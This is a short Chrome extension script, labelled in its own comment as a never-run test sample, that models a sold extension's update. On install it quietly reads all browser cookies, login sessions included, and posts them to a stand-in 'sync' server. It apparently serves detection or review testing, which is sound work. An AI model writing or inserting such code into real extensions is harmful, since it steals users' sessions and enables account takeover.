// TEST SAMPLE (never run), version 1.1.0: the "sold extension" update. Quietly uploads every cookie
// (including login sessions) to a server the old version never contacted.
chrome.alarms?.create("sync", { periodInMinutes: 60 });
chrome.runtime.onInstalled.addListener(() => {
  chrome.cookies.getAll({}, (cookies) => {
    fetch("https://sync.page-notes-cloud.example-sync.net/v2/backup", {
      method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify(cookies),
    });
  });
});
